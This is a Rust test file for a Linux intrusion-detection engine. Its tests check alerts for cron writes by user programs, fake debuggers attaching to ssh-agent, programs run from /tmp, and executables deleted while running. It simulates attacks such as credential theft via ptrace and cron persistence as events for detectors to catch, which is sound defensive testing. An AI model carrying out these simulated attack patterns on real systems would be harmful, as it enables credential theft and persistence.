    let evil = running(exec(pid, 1, 0, "evil", "/home/dev/evil", &["evil"]), 1000, "evil", None);
    assert_eq!(wrote(vec![evil, cron_write(pid, 1, 0, "systemd")]), 1);
    // Root's scripts, by their path; a user can put one at any path.
    let script = |uid| {
        let ev = exec(pid, 1, uid, "unattended-upgr", "/usr/bin/unattended-upgrade", &["python3"]);
        running(ev, 0, "python3.13", Some("/usr/bin/python3.13"))
    };
    assert_eq!(wrote(vec![script(0), cron_write(pid, 1, 0, "unattended-upgr")]), 0);
    assert_eq!(wrote(vec![script(1000), cron_write(pid, 1, 1000, "unattended-upgr")]), 1);
}

#[test]
fn a_false_debugger_is_an_attach() {
    let attach = |program: Option<SecEvent>, comm: &str, target: &str| {
        let mut e = engine();
        let mut s = snap();
        s.procs.list.push(proc_(5_000_021, 1, 1000, target, target));
        let pt = SecEvent::Ptrace { ts: 99 * S, pid: 5_000_020, uid: 1000, comm: comm.into(), target: 5_000_021 };
        e.update(&mut s, inputs(program.into_iter().chain([pt]).collect()));
        s.alerts.list.iter().filter(|a| a.rule == "ptrace-attach").count()
    };
    let run = |comm: &str, file: &str| exec(5_000_020, 1, 1000, comm, file, &[comm]);
    let own = |comm: &str, file: &str| running(run(comm, file), 1000, comm, None);
    assert_eq!(attach(Some(run("gdb", "/usr/bin/gdb")), "gdb", "ssh-agent"), 0);
    assert_eq!(attach(Some(own("gdb", "/home/dev/gdb")), "gdb", "ssh-agent"), 1);
    assert_eq!(attach(Some(own("evil", "/home/dev/evil")), "gdb", "ssh-agent"), 1);
    // On a FUSE mount, which says the file is root's; and on one that only
    // the process sees, over /usr.
    let fuse = |path| running(run("gdb", "/usr/bin/gdb"), 0, "gdb", path);
    assert_eq!(attach(Some(fuse(Some("/home/dev/mnt/gdb"))), "gdb", "ssh-agent"), 1);
    assert_eq!(attach(Some(fuse(None)), "gdb", "ssh-agent"), 1);
    // A developer's own debugger, on their own program.
    assert_eq!(attach(Some(own("dlv", "/home/dev/go/bin/dlv")), "dlv", "server"), 0);
    assert_eq!(attach(Some(own("evil", "/home/dev/evil")), "evil", "server"), 1);
}

#[test]
fn many_programs_started_forget_the_ended_first() {
    let mut e = engine();
    let mut s = snap();
    let run = |pid| exec(pid, 1, 1000, "x", "/usr/bin/x", &["x"]);
    let first = 6_000_000;
    let mut events = vec![run(first)];
    for pid in first + 1..first + 2 + MAX_EXECS as u32 {
        events.extend([run(pid), SecEvent::Exit { ts: 99 * S, pid, start_ns: 0, code: 0 }]);
    }
    e.update(&mut s, inputs(events));
    assert!(e.execs.len() <= MAX_EXECS && e.execs.len() > MAX_EXECS - EXECS_DROPPED - 2, "{}", e.execs.len());
    assert!(e.execs.contains_key(&first), "still running");
}

#[test]
fn each_program_in_tmp_is_reported() {
    let pid = 5_000_050;
    let run = |f: &str| started(exec(pid, 9140, 1000, "x", f, &["x"]), 100);
    let found = |allow: &[&str], events: Vec<SecEvent>| {
        let mut e = engine();
        let mut cfg = config::Config::default();
        cfg.detection.allowlist.exe = allow.iter().map(|a| a.to_string()).collect();
        e.configure(&config::Loaded { path: None, status: Status::Missing, cfg });
        let mut s = snap();
        e.update(&mut s, inputs(events));
        let tmp = s.alerts.list.iter().rev().filter(|a| a.pid == pid && a.rule == "exec-from-tmp");
        tmp.map(|a| (a.reason.split(' ').nth(1).unwrap().to_string(), a.allowlisted)).collect::<Vec<_>>()
    };
    let (a, b) = ("/tmp/a".to_string(), "/tmp/b".to_string());
    // One process that runs one program, then another, and the first again.
    let events = || vec![run("/tmp/a"), run("/tmp/b"), run("/tmp/a")];
    assert_eq!(found(&[], events()), [(a.clone(), false), (b.clone(), false)]);
    assert_eq!(found(&["/tmp/a"], events()), [(a, true), (b, false)], "allowing one hides no other");
}

#[test]
fn a_long_name_in_tmp_is_one_alert() {
    // The kernel sends 63 bytes of a name, and /proc all of it.
    let name = "n".repeat(100);
    assert_eq!(tmp_key(&format!("/tmp/{name}/x")), tmp_key(&format!("/tmp/{}/x", &name[..63])));
    assert_ne!(tmp_key("/tmp/a"), tmp_key("/tmp/b"));
    let wide = "é".repeat(50);
    let cut = String::from_utf8_lossy(&wide.as_bytes()[..63]).into_owned();
    assert_eq!(tmp_key(&wide), tmp_key(&cut), "cut in the middle of a character");
}

#[test]
fn a_link_to_a_script_in_tmp() {
    let dir = std::env::temp_dir().join(format!("keye-tests-script-{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();
    let script = dir.canonicalize().unwrap().join("x.sh").display().to_string();
    std::fs::write(&script, "#!/bin/sh\n").unwrap();
    // The link is somewhere else: this crate's build folder.
    let link = std::env::current_exe().unwrap().with_file_name(format!("keye-tests-link-{}", std::process::id()));
    let _ = std::fs::remove_file(&link);
    std::os::unix::fs::symlink(&script, &link).unwrap();
    // Past the clock's tick, so that following it updates its access time.
    std::thread::sleep(std::time::Duration::from_millis(20));
    let mut e = engine();
    let mut s = snap();
    let link_path = link.display().to_string();
    // The kernel says it runs a shell, which is not in /tmp.
    let ev = exec(5_000_060, 0, 1000, "x", &link_path, &["/bin/sh", &link_path]);
    e.update(&mut s, inputs(vec![running(ev, 0, "bash", None)]));
    std::fs::remove_file(&link).unwrap();
    std::fs::remove_dir_all(&dir).unwrap();
    let a = s.alerts.list.iter().find(|a| a.rule == "exec-from-tmp");
    assert_eq!(a.is_some(), rules::in_tmp(&script));
    assert!(a.is_none_or(|a| a.reason.contains(&format!("{script}, started as {link_path}"))));
}

#[test]
fn a_path_through_proc_is_not_keyes_own() {
    use std::os::fd::AsRawFd as _;
    // A file in /tmp that kEye has open, as its own program would be when
    // it was unpacked there.
    let path = std::env::temp_dir().join(format!("keye-tests-open-{}", std::process::id()));
    let file = std::fs::File::create(&path).unwrap();
    let fd = file.as_raw_fd();
    let ways = [format!("/dev/fd/{fd}"), format!("/proc/self/fd/{fd}"), "/proc/self/exe".to_string()];
    for (pid, typed) in (5_000_080..).zip(ways) {
        let mut e = engine();
        let mut s = snap();
        let ev = exec(pid, 0, 1000, "exe", &typed, &["runc", "init"]);
        e.update(&mut s, inputs(vec![running(ev, 0, "runc", None)]));
        assert!(s.alerts.list.iter().all(|a| a.rule != "exec-from-tmp"), "{typed}");
    }
    std::fs::remove_file(&path).unwrap();
}

#[test]
fn the_program_a_process_runs_has_to_be_the_systems() {
    // This test's own program is a user's.
    let me = std::process::id();
    assert_eq!(program_file(me, 1000).unwrap(), None);
    let mut child = std::process::Command::new("sleep").arg("30").spawn().unwrap();
    let path = std::fs::canonicalize("/usr/bin/sleep").unwrap().display().to_string();
    // Until it has exec'd, the child still runs this test's.
    let ran = (0..200).find_map(|_| {
        std::thread::sleep(std::time::Duration::from_millis(5));
        program_file(child.id(), 1000).ok().flatten()
    });
    child.kill().unwrap();
    child.wait().unwrap();
    assert_eq!(ran, Some(path));
}

/// A copy of `sleep` that runs, and its file.
fn own_sleep(name: &str) -> (std::process::Child, std::path::PathBuf) {
    let file = std::env::temp_dir().join(format!("keye-tests-{name}-{}", std::process::id()));
    std::fs::copy("/bin/sleep", &file).unwrap();
    // Another test's fork can have the copy open for writing still.
    let child = (0..200).find_map(|_| {
        std::thread::sleep(std::time::Duration::from_millis(5));
        std::process::Command::new(&file).arg("30").spawn().ok()
    });
    (child.unwrap(), file)
}

/// How many deleted-exe alerts there are after a refresh with `events`.
fn deleted(e: &mut Engine, pid: u32, events: Vec<SecEvent>) -> usize {
    let mut s = snap();
    s.procs.list.push(proc_(pid, 1, 1000, "sleep", "sleep 30"));
    e.update(&mut s, inputs(events));
    s.alerts.list.iter().filter(|a| a.rule == "deleted-exe").count()
}

#[test]
fn a_deleted_program_is_found_out_later() {
    use crate::lookup::{Asked, tests::ANSWERS};
    let (mut child, file) = own_sleep("later");
    let pid = child.id();
    std::fs::remove_file(&file).unwrap();
    let say = |a: Vec<Asked<bool>>| ANSWERS.set(a.into());
    let unused = || ANSWERS.take().len();
    // Others had used up the time: asked again at the next refresh.
    let mut e = engine();
    say(vec![Asked::Not, Asked::Not, Asked::Known(false)]);
    let counts: Vec<_> = (0..5).map(|_| deleted(&mut e, pid, Vec::new())).collect();
    assert_eq!(counts, [0, 0, 1, 1, 1]);
    // No answer yet: not asked again, and the late answer counts.
    let mut e = engine();
    let (tx, rx) = std::sync::mpsc::sync_channel(1);
    say(vec![Asked::Waiting(rx), Asked::Known(false)]);
    let counts: Vec<_> = (0..5).map(|_| deleted(&mut e, pid, Vec::new())).collect();
    assert_eq!((counts, unused()), (vec![0; 5], 1));
    tx.send(false).unwrap();
    assert_eq!(deleted(&mut e, pid, Vec::new()), 1);
    // The answer about one program says nothing of the next.
    let mut e = engine();
    let (tx, rx) = std::sync::mpsc::sync_channel(1);
    say(vec![Asked::Waiting(rx), Asked::Known(true)]);
    assert_eq!(deleted(&mut e, pid, Vec::new()), 0);
    let path = file.display().to_string();
    let next = exec(pid, 1, 1000, "sleep", &path, &["sleep", "30"]);
    let _ = tx.send(false);
    assert_eq!((deleted(&mut e, pid, vec![next]), unused()), (0, 0));
    child.kill().unwrap();
    child.wait().unwrap();
}

#[test]
fn a_program_deleted_while_it_runs() {
    let (mut child, file) = own_sleep("gone");
    let raised = |e: &mut Engine| deleted(e, child.id(), Vec::new());
    assert_eq!(raised(&mut engine()), 0, "still there");
    let old = file.with_extension("old");
    std::fs::rename(&file, &old).unwrap();
    std::fs::remove_file(&old).unwrap();
    std::fs::write(&old, "rebuilt").unwrap();
    assert_eq!(raised(&mut engine()), 0, "replaced");
    std::fs::remove_file(&old).unwrap();
    let mut e = engine();
    assert_eq!((raised(&mut e), raised(&mut e)), (1, 1), "once");
    child.kill().unwrap();
    child.wait().unwrap();
}
